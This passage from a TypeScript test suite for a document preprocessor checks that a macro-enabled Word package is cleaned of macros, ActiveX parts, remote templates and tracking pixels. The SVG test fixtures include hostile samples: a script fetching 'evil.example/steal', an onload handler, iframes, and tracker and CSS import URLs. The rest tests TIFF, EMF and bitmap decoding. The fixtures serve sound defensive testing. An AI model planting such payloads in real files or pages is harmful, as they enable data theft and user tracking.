		const contentTypesXml = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>
  <Default Extension="svg" ContentType="image/svg+xml"/>
  <Default Extension="png" ContentType="image/png"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>
  <Override PartName="/word/vbaData.xml" ContentType="application/vnd.ms-word.vbaData+xml"/>
  <Override PartName="/word/activeX/activeX1.xml" ContentType="application/vnd.ms-office.activeX+xml"/>
</Types>`;

		const documentRelsXml = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rIdVba" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>
  <Relationship Id="rIdVbaCustom" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="customPayload.bin"/>
  <Relationship Id="rIdActiveX" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/control" Target="activeX/activeX1.xml"/>
  <Relationship Id="rIdTracker" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://evil-tracker.example/beacon.gif" TargetMode="External"/>
  <Relationship Id="rIdTemplate" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil-tracker.example/template.dotm" TargetMode="External"/>
  <Relationship Id="rIdLink" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://obsidian.md" TargetMode="External"/>
  <Relationship Id="rIdSvg" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/diagram.svg"/>
  <Relationship Id="rIdPng" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/fallback.png"/>
</Relationships>`;

		const documentXml = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">
  <w:body>
    <w:p>
      <w:hyperlink r:id="rIdLink"><w:r><w:t>Obsidian</w:t></w:r></w:hyperlink>
    </w:p>
    <w:p>
      <a:blip r:embed="rIdPng">
        <a:extLst>
          <a:ext uri="{96DAC541-7B7A-43D3-8B79-37D633B846F1}">
            <asvg:svgBlip xmlns:asvg="http://schemas.microsoft.com/office/drawing/2016/SVG/main" r:embed="rIdSvg"/>
          </a:ext>
        </a:extLst>
      </a:blip>
    </w:p>
  </w:body>
</w:document>`;

		const maliciousPandocSvg = `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 200 100" onload="alert('xss')">
  <script>fetch('https://evil.example/steal')</script>
  <foreignObject width="100" height="50"><iframe src="https://evil.example"></iframe></foreignObject>
  <rect x="10" y="10" width="80" height="40" fill="#2266cc" onclick="evil()"/>
  <circle cx="150" cy="50" r="25" fill="#10b981"/>
  <image href="https://evil-tracker.example/svg-pixel.png" width="1" height="1"/>
  <image xlink:href="http://evil-tracker.example/svg-pixel-2.png" width="1" height="1"/>
</svg>`;

		const docmZip = zipSync({
			"[Content_Types].xml": encodePart(contentTypesXml),
			"word/document.xml": encodePart(documentXml),
			"word/_rels/document.xml.rels": encodePart(documentRelsXml),
			"word/vbaProject.bin": new Uint8Array([0xd0, 0xcf, 0x11, 0xe0, 1, 2, 3, 4]),
			"word/customPayload.bin": new Uint8Array([9, 8, 7, 6]),
			"word/vbaData.xml": utf8Encoder.encode("<vbaData/>"),
			"word/activeX/activeX1.xml": utf8Encoder.encode("<ax:ocx/>"),
			"word/activeX/activeX1.bin": new Uint8Array([5, 4, 3, 2]),
			"word/media/diagram.svg": utf8Encoder.encode(maliciousPandocSvg),
			"word/media/fallback.png": new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
		});

		const result = await preprocessOoxmlPackage(docmZip, { format: "docm" });
		expect(result.sanitizationReport.macrosStripped).toBe(true);
		expect(result.sanitizationReport.activeXStripped).toBe(true);
		expect(result.sanitizationReport.svgsSanitized).toBe(1);
		expect(result.sanitizationReport.externalTrackingBlocked).toBeGreaterThanOrEqual(4);
		expect(result.svgBlipsUpgradedCount).toBe(1);

		const outEntries = unzipSync(result.data);
		// Executable parts stripped
		expect(outEntries["word/vbaProject.bin"]).toBeUndefined();
		expect(outEntries["word/customPayload.bin"]).toBeUndefined();
		expect(outEntries["word/vbaData.xml"]).toBeUndefined();
		expect(outEntries["word/activeX/activeX1.xml"]).toBeUndefined();
		expect(outEntries["word/activeX/activeX1.bin"]).toBeUndefined();

		// Relationships sanitized: tracking pixels gone, user hyperlink kept
		const outRels = utf8Decoder.decode(outEntries["word/_rels/document.xml.rels"]);
		expect(outRels).not.toContain("vbaProject");
		expect(outRels).not.toContain("customPayload");
		expect(outRels).not.toContain("activeX1");
		expect(outRels).not.toContain("evil-tracker.example");
		expect(outRels).toContain("https://obsidian.md");
		expect(outRels).toContain("media/diagram.svg");

		// Content types cleaned and upgraded from macroEnabled
		const outCt = utf8Decoder.decode(outEntries["[Content_Types].xml"]);
		expect(outCt).not.toContain("vbaProject");
		expect(outCt).not.toContain("vbaData");
		expect(outCt).not.toContain("activeX");
		expect(outCt).toContain(
			"application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"
		);

		// SVG sanitized: malicious tags/handlers/external hrefs gone, shapes intact
		const outSvg = utf8Decoder.decode(outEntries["word/media/diagram.svg"]);
		expect(outSvg).not.toContain("<script");
		expect(outSvg).not.toContain("foreignObject");
		expect(outSvg).not.toContain("onload");
		expect(outSvg).not.toContain("onclick");
		expect(outSvg).not.toContain("evil-tracker.example");
		expect(outSvg).toContain("<rect");
		expect(outSvg).toContain("<circle");

		const reparsedSvg = new DOMParser().parseFromString(outSvg, "image/svg+xml");
		expect(reparsedSvg.getElementsByTagName("parsererror")).toHaveLength(0);

		// <a:blip> upgraded to vector rIdSvg
		const outDoc = utf8Decoder.decode(outEntries["word/document.xml"]);
		expect(outDoc).toContain('<a:blip r:embed="rIdSvg"');
		for (const xml of [outRels, outCt, outDoc]) {
			expect(xml).toContain('encoding="UTF-8"');
		}
	});

	it("removes external SVG presentation URLs while preserving local paint references", () => {
		const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(#paint)" ' +
			'stroke="url(https://example.test/paint.svg#stroke)" ' +
			'filter="url(https://example.test/filter.svg#filter)"/></svg>';
		const { svg: clean, externalRefsBlocked } = sanitizeSvgWithReport(svg);
		expect(externalRefsBlocked).toBe(2);
		expect(clean).not.toContain("example.test");
		expect(clean).toContain('fill="url(#paint)"');
	});

	it("strips external CSS url() and protocol-relative hrefs inside standalone SVG", () => {
		const svg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 50 50">
  <style>@import url('https://evil.test/a.css'); .box { fill: url(//evil.test/grad.svg#g); }</style>
  <rect class="box" width="50" height="50" style="background: url('http://evil.test/bg.png')"/>
  <image href="//evil.test/pixel.png" width="1" height="1"/>
</svg>`;
		const { svg: clean, externalRefsBlocked } = sanitizeSvgWithReport(svg);
		expect(externalRefsBlocked).toBeGreaterThanOrEqual(3);
		expect(clean).not.toContain("evil.test");
		expect(clean).toContain("<rect");
	});
});

describe("TIFF Decoder, Pure-TS PNG Encoder & Embedded TIFF Transcoding", () => {
	it("decodes single-page TIFF and encodes exact lossless RGBA PNG bytes", () => {
		const width = 4;
		const height = 3;
		const rgba = new Uint8Array(width * height * 4);
		for (let i = 0; i < width * height; i++) {
			rgba[i * 4] = (i * 21) & 0xff;
			rgba[i * 4 + 1] = (255 - i * 17) & 0xff;
			rgba[i * 4 + 2] = (i * 37 + 10) & 0xff;
			rgba[i * 4 + 3] = i % 2 === 0 ? 255 : 180;
		}

		const tiffBytes = new Uint8Array(UTIF.encodeImage(rgba, width, height));
		const pages = decodeTiffPages(tiffBytes);
		expect(pages).toHaveLength(1);
		expect(pages[0]?.pageIndex).toBe(0);
		expect(pages[0]?.width).toBe(width);
		expect(pages[0]?.height).toBe(height);
		expect(pages[0]?.dpiX).toBe(72);
		expect(pages[0]?.dpiY).toBe(72);
		expect(Array.from(pages[0]?.rgba ?? [])).toEqual(Array.from(rgba));

		const pngBytes = rgbaToPngBytes(pages[0]!.rgba, width, height);
		// PNG 8-byte signature
		expect(Array.from(pngBytes.subarray(0, 8))).toEqual([
			0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
		]);

		// Verify IHDR chunk
		const view = new DataView(pngBytes.buffer, pngBytes.byteOffset, pngBytes.byteLength);
		expect(view.getUint32(8, false)).toBe(13);
		expect(utf8Decoder.decode(pngBytes.subarray(12, 16))).toBe("IHDR");
		expect(view.getUint32(16, false)).toBe(width);
		expect(view.getUint32(20, false)).toBe(height);
		expect(pngBytes[24]).toBe(8); // bit depth
		expect(pngBytes[25]).toBe(6); // RGBA color type

		// Verify IDAT decompresses to exact original pixels
		const idatOffset = 8 + (12 + 13);
		const idatLen = view.getUint32(idatOffset, false);
		expect(utf8Decoder.decode(pngBytes.subarray(idatOffset + 4, idatOffset + 8))).toBe("IDAT");
		const compressedScanlines = pngBytes.subarray(idatOffset + 8, idatOffset + 8 + idatLen);
		const decompressed = unzlibSync(compressedScanlines);
		const rowBytes = width * 4;
		for (let y = 0; y < height; y++) {
			expect(decompressed[y * (rowBytes + 1)]).toBe(0);
			const rowSlice = decompressed.subarray(
				y * (rowBytes + 1) + 1,
				y * (rowBytes + 1) + 1 + rowBytes
			);
			const expectedSlice = rgba.subarray(y * rowBytes, (y + 1) * rowBytes);
			expect(Array.from(rowSlice)).toEqual(Array.from(expectedSlice));
		}

		// Verify tiffFirstPageToPng produces identical PNG bytes
		expect(Array.from(tiffFirstPageToPng(tiffBytes))).toEqual(Array.from(pngBytes));
	});

	it("decodes multi-page TIFF buffers into distinct pages with exact pixels", () => {
		const page0Rgba = new Uint8Array([
			255, 0, 0, 255, 0, 255, 0, 255, 0, 0, 255, 255, 255, 255, 0, 255,
		]);
		const page1Rgba = new Uint8Array([
			10, 20, 30, 255, 40, 50, 60, 255, 70, 80, 90, 255, 100, 110, 120, 255, 130, 140, 150, 255,
			160, 170, 180, 255,
		]);
		const multiTiff = buildMultiPageTiff([
			{ width: 2, height: 2, rgba: page0Rgba },
			{ width: 3, height: 2, rgba: page1Rgba },
		]);

		const decoded = decodeTiffPages(multiTiff);
		expect(decoded).toHaveLength(2);
		expect(decoded[0]?.width).toBe(2);
		expect(decoded[0]?.height).toBe(2);
		expect(decoded[0]?.dpiX).toBe(150);
		expect(Array.from(decoded[0]?.rgba ?? [])).toEqual(Array.from(page0Rgba));
		expect(decoded[1]?.width).toBe(3);
		expect(decoded[1]?.height).toBe(2);
		expect(Array.from(decoded[1]?.rgba ?? [])).toEqual(Array.from(page1Rgba));
	});

	it("transcodes embedded .tiff inside synthetic .docx to valid .png and updates .rels and [Content_Types].xml", async () => {
		const rgba = new Uint8Array([200, 100, 50, 255, 10, 20, 30, 255, 40, 50, 60, 255, 70, 80, 90, 255]);
		const tiffBytes = new Uint8Array(UTIF.encodeImage(rgba, 2, 2));

		const docxZip = zipSync({
			"[Content_Types].xml": utf8Encoder.encode(`<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="tiff" ContentType="image/tiff"/>
  <Override PartName="/word/media/scan.tiff" ContentType="image/tiff"/>
</Types>`),
			"word/document.xml": utf8Encoder.encode(`<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>`),
			"word/_rels/document.xml.rels": utf8Encoder.encode(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rIdImg1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/scan.tiff"/>
</Relationships>`),
			"word/media/scan.tiff": tiffBytes,
		});

		const result = await preprocessOoxmlPackage(docxZip, { format: "docx" });
		expect(result.transcodedMedia).toEqual([
			{
				originalPath: "word/media/scan.tiff",
				newPath: "word/media/scan.png",
				sourceFormat: "tiff",
				targetFormat: "png",
			},
		]);

		const entries = unzipSync(result.data);
		expect(entries["word/media/scan.tiff"]).toBeUndefined();
		const png = entries["word/media/scan.png"];
		expect(png).toBeDefined();
		expect(Array.from(png!.subarray(0, 4))).toEqual([0x89, 0x50, 0x4e, 0x47]);

		const rels = utf8Decoder.decode(entries["word/_rels/document.xml.rels"]);
		expect(rels).toContain('Target="media/scan.png"');
		expect(rels).not.toContain("scan.tiff");

		const ct = utf8Decoder.decode(entries["[Content_Types].xml"]);
		expect(ct).toContain('Extension="png"');
		expect(ct).toContain('ContentType="image/png"');
		expect(ct).toContain('PartName="/word/media/scan.png"');
	});
});

describe("Metafile Decoder (.emf/.wmf/.emz/.wmz) & Raw DIB-to-BMP Header Restoration", () => {
	it("decodes EMF, gzipped EMZ, WMF, and gzipped WMZ into sanitized SVG with accurate aspect ratio", () => {
		// EMF with rclFrame = 5080 x 2540 (2" x 1" -> 192 x 96 px at 96 DPI)
		const emf = buildMinimalValidEmf(200, 100, 5080, 2540);
		const emfDims = parseEmfHeaderDimensions(emf);
		expect(emfDims.width).toBe(192);
		expect(emfDims.height).toBe(96);
		expect(emfDims.mapMode).toBe(8);

		const decodedEmf = decodeMetafileToSvg(emf, "emf");
		expect(decodedEmf.isFallback).toBe(false);
		expect(decodedEmf.format).toBe("emf");
		expect(decodedEmf.width).toBe(192);
		expect(decodedEmf.height).toBe(96);
		expect(decodedEmf.svgString).toContain("<svg");
		expect(decodedEmf.svgElement.tagName.toLowerCase()).toBe("svg");

		// Gzipped EMZ round-trip
		const emz = gzipSync(emf);
		const decodedEmz = decodeMetafileToSvg(emz, "emz");
		expect(decodedEmz.isFallback).toBe(false);
		expect(decodedEmz.format).toBe("emf");
		expect(decodedEmz.width).toBe(192);
		expect(decodedEmz.height).toBe(96);

		// Aldus Placeable WMF: 2880 x 1440 twips at 1440 units/inch -> 192 x 96 px
		const wmf = buildMinimalValidPlaceableWmf(2880, 1440, 1440);
		const wmfDims = parseWmfHeaderDimensions(wmf);
		expect(wmfDims.width).toBe(192);
		expect(wmfDims.height).toBe(96);

		const wmz = gzipSync(wmf);
		const decodedWmz = decodeMetafileToSvg(wmz, "wmz");
		expect(decodedWmz.isFallback).toBe(false);
		expect(decodedWmz.format).toBe("wmf");
		expect(decodedWmz.width).toBe(192);
		expect(decodedWmz.height).toBe(96);
		expect(decodedWmz.svgString).toContain("<svg");

		// Graceful fallback on corrupted metafile without throwing
		const malformed = new Uint8Array([0x00, 0x01, 0x02, 0x03, 0xff]);
		const fallback = decodeMetafileToSvg(malformed, "wmz");
		expect(fallback.isFallback).toBe(true);
		expect(fallback.svgString).toContain("<svg");
		expect(fallback.svgBytes.byteLength).toBeGreaterThan(0);
	});

	it("transcodes embedded .emz and .dib inside synthetic .pptx updating ../media/ relative targets", async () => {
		const emz = gzipSync(buildMinimalValidEmf(160, 80, 5080, 2540));
		const rawDib = buildRawDibInfoHeader(4, 4, 24, 0);

		const pptxZip = zipSync({
			"[Content_Types].xml": utf8Encoder.encode(`<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
</Types>`),
			"ppt/slides/slide1.xml": utf8Encoder.encode(`<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"/>`),
			"ppt/slides/_rels/slide1.xml.rels": utf8Encoder.encode(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="../media/vector.emz"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="../media/bitmap.dib"/>
</Relationships>`),
			"ppt/media/vector.emz": emz,
			"ppt/media/bitmap.dib": rawDib,
		});

		const result = await preprocessOoxmlPackage(pptxZip, { format: "pptx" });
		const entries = unzipSync(result.data);
		expect(entries["ppt/media/vector.emz"]).toBeUndefined();
		expect(entries["ppt/media/vector.svg"]).toBeDefined();
		expect(entries["ppt/media/bitmap.dib"]).toBeUndefined();
		expect(entries["ppt/media/bitmap.bmp"]).toBeDefined();
		expect(isBmpBuffer(entries["ppt/media/bitmap.bmp"]!)).toBe(true);

		const slideRels = utf8Decoder.decode(entries["ppt/slides/_rels/slide1.xml.rels"]);
		expect(slideRels).toContain('Target="../media/vector.svg"');
		expect(slideRels).toContain('Target="../media/bitmap.bmp"');
	});

	it("restores valid 14-byte BITMAPFILEHEADER on raw DIBs and leaves existing BMPs untouched", () => {
		// 24-bit BITMAPINFOHEADER (no palette): pixel offset = 14 + 40 = 54
		const dib24 = buildRawDibInfoHeader(4, 2, 24, 0);
		expect(isDibBuffer(dib24)).toBe(true);
		expect(isBmpBuffer(dib24)).toBe(false);

		const bmp24 = ensureBmpHeader(dib24);
		expect(isBmpBuffer(bmp24)).toBe(true);
		const view24 = new DataView(bmp24.buffer);
		expect(bmp24[0]).toBe(0x42); // 'B'
		expect(bmp24[1]).toBe(0x4d); // 'M'
		expect(view24.getUint32(2, true)).toBe(14 + dib24.byteLength);
		expect(view24.getUint32(10, true)).toBe(54);

		// Calling ensureBmpHeader again on a valid BMP is a no-op
		expect(ensureBmpHeader(bmp24)).toBe(bmp24);

		// 8-bit indexed BITMAPINFOHEADER (256 palette entries): pixel offset = 14 + 40 + 1024 = 1078
		const dib8 = buildRawDibInfoHeader(4, 4, 8, 256);
		const bmp8 = ensureBmpHeader(dib8);
		expect(new DataView(bmp8.buffer).getUint32(10, true)).toBe(1078);

		// 4-bit BITMAPCOREHEADER (12 bytes + 16*3 = 48 bytes RGBTRIPLE palette): pixel offset = 14 + 12 + 48 = 74
		const coreDib = new Uint8Array(12 + 48 + 8);
		const coreView = new DataView(coreDib.buffer);
		coreView.setUint32(0, 12, true);
		coreView.setUint16(4, 4, true); // width
		coreView.setUint16(6, 2, true); // height
		coreView.setUint16(8, 1, true); // planes
		coreView.setUint16(10, 4, true); // bitCount
		const coreBmp = ensureBmpHeader(coreDib);
		expect(isBmpBuffer(coreBmp)).toBe(true);
		expect(new DataView(coreBmp.buffer).getUint32(10, true)).toBe(74);
	});

	it("detects misnamed PNG stored with .emf extension and writes native .png into preprocessed OOXML ZIP", async () => {
		const rgba = new Uint8Array([
			255, 0, 0, 255, 0, 255, 0, 255, 0, 0, 255, 255, 255, 255, 0, 255, 10, 20, 30, 255,
			40, 50, 60, 255,
		]);
		const realPng = rgbaToPngBytes(rgba, 3, 2);

		const sniffed = detectMisnamedRaster(realPng);
		expect(sniffed).not.toBeNull();
		expect(sniffed?.ext).toBe("png");
		expect(sniffed?.width).toBe(3);
		expect(sniffed?.height).toBe(2);

		const decoded = decodeMetafileToSvg(realPng, "emf");
		expect(decoded.isFallback).toBe(false);
		expect(decoded.width).toBe(3);
		expect(decoded.height).toBe(2);
		expect(decoded.rasterExt).toBe("png");
		expect(decoded.rasterBytes).toEqual(realPng);
		expect(decoded.svgString).toContain("<image");
		expect(decoded.svgString).toContain("data:image/png;base64,");

		// Also verify misnamed JPEG SOF dimension sniffing
		const fakeJpeg = new Uint8Array([
			0xff, 0xd8, 0xff, 0xc0, 0x00, 0x0b, 0x08, 0x01, 0x20, 0x02, 0x40, 0x01, 0x01, 0x11,
			0x00, 0xff, 0xd9,
		]);
		const sniffedJpg = detectMisnamedRaster(fakeJpeg);
		expect(sniffedJpg?.ext).toBe("jpeg");
		expect(sniffedJpg?.width).toBe(0x0240);
		expect(sniffedJpg?.height).toBe(0x0120);

		// End-to-end PPTX preprocessing writes .png directly instead of wrapping base64 in .svg
		const pptxZip = zipSync({
			"[Content_Types].xml": utf8Encoder.encode(`<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
</Types>`),
			"ppt/slides/slide1.xml": utf8Encoder.encode(`<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"/>`),
			"ppt/slides/_rels/slide1.xml.rels": utf8Encoder.encode(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="../media/photo.emf"/>
</Relationships>`),
			"ppt/media/photo.emf": realPng,
		});

		const result = await preprocessOoxmlPackage(pptxZip, { format: "pptx" });
		expect(result.transcodedMedia).toEqual([
			{
				originalPath: "ppt/media/photo.emf",
				newPath: "ppt/media/photo.png",
				sourceFormat: "emf",
				targetFormat: "png",
			},
		]);
		const entries = unzipSync(result.data);
		expect(entries["ppt/media/photo.emf"]).toBeUndefined();
		expect(entries["ppt/media/photo.svg"]).toBeUndefined();
		expect(entries["ppt/media/photo.png"]).toEqual(realPng);
		expect(utf8Decoder.decode(entries["ppt/slides/_rels/slide1.xml.rels"])).toContain(
			'Target="../media/photo.png"'
		);
		expect(utf8Decoder.decode(entries["[Content_Types].xml"])).toContain('Extension="png"');
	});

	it("transforms ellipse control points in standalone and accumulated paths", () => {
		const record = (type: number, values: number[] = [], floats = false): Uint8Array => {
			const bytes = new Uint8Array(8 + values.length * 4);
			const v = new DataView(bytes.buffer);
			v.setUint32(0, type, true);
			v.setUint32(4, bytes.length, true);
			values.forEach((n, i) => {
				if (floats) {
					v.setFloat32(8 + i * 4, n, true);
				} else {
					v.setInt32(8 + i * 4, n, true);
				}
			});
			return bytes;
		};
		const ellipse = record(42, [0, 0, 100, 40]);
		for (const inPath of [false, true]) {
			const records = inPath
				? [record(59), ellipse, record(60), record(63, [0, 0, 200, 200])]
				: [ellipse];
			const render = (matrix: number[]): string | null => {
				const emf = buildEmfFromRecords(200, 200, 0, 0, [record(35, matrix, true), ...records]);
				return tryRenderExtendedGdiEmf(emf, {
					...parseEmfHeaderDimensions(emf),
					width: 200,
					height: 200,
				});
			};
			expect(render([0, 1, -1, 0, 100, 0])).toContain("M80 100C68.95 100 60 77.61 60 50");
			expect(render([1, 0, 1, 1, 0, 0])).toContain("M120 20C131.05 31.05 117.61 40 90 40");
		}
	});

	it("decodes EMF+ bitmap-only metafiles (multi-part 32bpp PARGB pixel bitmap & compressed PNG)", async () => {
		// 1) 2x2 32bpp PARGB (0x000E200B) with negative stride (bottom-up) split across 2 continued chunks
		// Top row (y=0 in final image, stored as row 1 because stride = -8):
		//   (0,0): premultiplied BGRA = [0, 0, 128, 128] -> un-premultiplied RGBA = [255, 0, 0, 128]
		//   (1,0): premultiplied BGRA = [0, 255, 0, 255] -> RGBA = [0, 255, 0, 255]
		// Bottom row (y=1 in final image, stored as row 0 because stride = -8):
		//   (0,1): premultiplied BGRA = [255, 0, 0, 255] -> RGBA = [0, 0, 255, 255]
		//   (1,1): premultiplied BGRA = [0, 0, 0, 0]     -> RGBA = [0, 0, 0, 0]
		const pargbPixels = new Uint8Array([
			255, 0, 0, 255, 0, 0, 0, 0,
			0, 0, 128, 128, 0, 255, 0, 255,
		]);
		const fullObjData = buildEmfPlusBitmapObjectData(
			2,
			2,
			-8,
			0x000e200b,
			0,
			pargbPixels
		);
		const splitAt = 20;
		const totalSizeBuf = new Uint8Array(4);
		new DataView(totalSizeBuf.buffer).setUint32(0, fullObjData.byteLength, true);
		const chunk1 = buildEmfPlusRecord(
			0x4008,
			0x8000 | (5 << 8) | 1,
			concatBytes(totalSizeBuf, fullObjData.subarray(0, splitAt))
		);
		const chunk2 = buildEmfPlusRecord(
			0x4008,
			(5 << 8) | 1,
			fullObjData.subarray(splitAt)
		);
		const emfPlusRaw = buildEmfFromRecords(200, 200, 5080, 5080, [
			buildEmrCommentEmfPlus([chunk1]),
			buildEmrCommentEmfPlus([chunk2]),
		]);

		const decodedRaw = decodeMetafileToSvg(emfPlusRaw, "emf");
		expect(decodedRaw.isFallback).toBe(false);
		expect(decodedRaw.width).toBe(2);
		expect(decodedRaw.height).toBe(2);
		expect(decodedRaw.rasterExt).toBe("png");
		expect(decodedRaw.rasterBytes).toBeDefined();
		expect(decodedRaw.svgString).toContain("<image");

		const decodedPx = decodePngRgbaPixels(decodedRaw.rasterBytes!);
		expect(decodedPx.width).toBe(2);
		expect(decodedPx.height).toBe(2);
		expect(Array.from(decodedPx.rgba)).toEqual([
			255, 0, 0, 128, 0, 255, 0, 255,
			0, 0, 255, 255, 0, 0, 0, 0,
		]);

		// 2) Compressed PNG inside EMF+ EmfPlusObject(Image)
		const embeddedPng = rgbaToPngBytes(
			new Uint8Array([12, 34, 56, 255, 78, 90, 120, 255]),
			2,
			1
		);
		const compObjData = buildEmfPlusBitmapObjectData(2, 1, 0, 0, 1, embeddedPng);
		const compRec = buildEmfPlusRecord(0x4008, (5 << 8) | 2, compObjData);
		const emfPlusCompressed = buildEmfFromRecords(200, 100, 5080, 2540, [
			buildEmrCommentEmfPlus([compRec]),
		]);

		const directImg = tryDecodeEmfPlusImage(emfPlusCompressed);
		expect(directImg).not.toBeNull();
		expect(directImg?.ext).toBe("png");
		expect(directImg?.width).toBe(2);
		expect(directImg?.height).toBe(1);

		const decodedComp = decodeMetafileToSvg(emfPlusCompressed, "emf");
		expect(decodedComp.isFallback).toBe(false);
		expect(decodedComp.rasterExt).toBe("png");
		expect(decodedComp.rasterBytes).toEqual(embeddedPng);

		// Preprocessing writes native .png into the PPTX archive
		const pptxZip = zipSync({
			"[Content_Types].xml": utf8Encoder.encode(`<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
</Types>`),
			"ppt/slides/slide1.xml": utf8Encoder.encode(`<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"/>`),
			"ppt/slides/_rels/slide1.xml.rels": utf8Encoder.encode(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="../media/emfplus.emf"/>
</Relationships>`),
			"ppt/media/emfplus.emf": emfPlusCompressed,
		});
		const pre = await preprocessOoxmlPackage(pptxZip, { format: "pptx" });
		expect(pre.transcodedMedia[0]).toEqual({
			originalPath: "ppt/media/emfplus.emf",
			newPath: "ppt/media/emfplus.png",
			sourceFormat: "emf",
			targetFormat: "png",
		});
		const outEntries = unzipSync(pre.data);
		expect(outEntries["ppt/media/emfplus.png"]).toEqual(embeddedPng);
	});

	it("renders classic GDI EMF with EMR_EXTTEXTOUTW, EMR_GRADIENTFILL, EMR_ALPHABLEND, and clip reset", () => {
		// Build EMR_EXTCREATEFONTINDIRECTW (82) handle=1: Arial, height=-24, bold=700, italic=1, esc=0
		const fontRec = new Uint8Array(104);
		const fv = new DataView(fontRec.buffer);
		fv.setUint32(0, 82, true);
		fv.setUint32(4, 104, true);
		fv.setUint32(8, 1, true); // ihFont
		fv.setInt32(12, -24, true); // lfHeight
		fv.setInt32(20, 0, true); // lfEscapement
		fv.setInt32(28, 700, true); // lfWeight (bold)
		fontRec[32] = 1; // lfItalic
		fontRec.set(encodeUtf16Le("Arial\0"), 40);

		const selectFontRec = new Uint8Array(12);
		new DataView(selectFontRec.buffer).setUint32(0, 37, true);
		new DataView(selectFontRec.buffer).setUint32(4, 12, true);
		new DataView(selectFontRec.buffer).setUint32(8, 1, true);

		const setTextColorRec = new Uint8Array(12);
		new DataView(setTextColorRec.buffer).setUint32(0, 24, true);
		new DataView(setTextColorRec.buffer).setUint32(4, 12, true);
		new DataView(setTextColorRec.buffer).setUint32(8, 0x00cc3311, true); // R=0x11, G=0x33, B=0xcc

		const setTextAlignRec = new Uint8Array(12);
		new DataView(setTextAlignRec.buffer).setUint32(0, 22, true);
		new DataView(setTextAlignRec.buffer).setUint32(4, 12, true);
		new DataView(setTextAlignRec.buffer).setUint32(8, 6 | 24, true); // TA_CENTER | TA_BASELINE

		// EMR_EXTTEXTOUTW (84): "CV Lecture"
		const textStr = "CV Lecture";
		const textUtf16 = pad4(encodeUtf16Le(textStr));
		const textRecSize = 76 + textUtf16.byteLength;
		const textRec = new Uint8Array(textRecSize);
		const tv = new DataView(textRec.buffer);
		tv.setUint32(0, 84, true);
		tv.setUint32(4, textRecSize, true);
		tv.setUint32(24, 2, true); // GM_ADVANCED
		tv.setFloat32(28, 1, true);
		tv.setFloat32(32, 1, true);
		tv.setInt32(36, 100, true); // ptlReference.x
		tv.setInt32(40, 50, true); // ptlReference.y
		tv.setUint32(44, textStr.length, true); // nChars
		tv.setUint32(48, 76, true); // offString
		tv.setUint32(52, 0, true); // fOptions (normal Unicode)
		textRec.set(textUtf16, 76);

		// EMR_EXTTEXTOUTW (84) with ETO_GLYPH_INDEX (0x10) should be skipped rather than emit gibberish
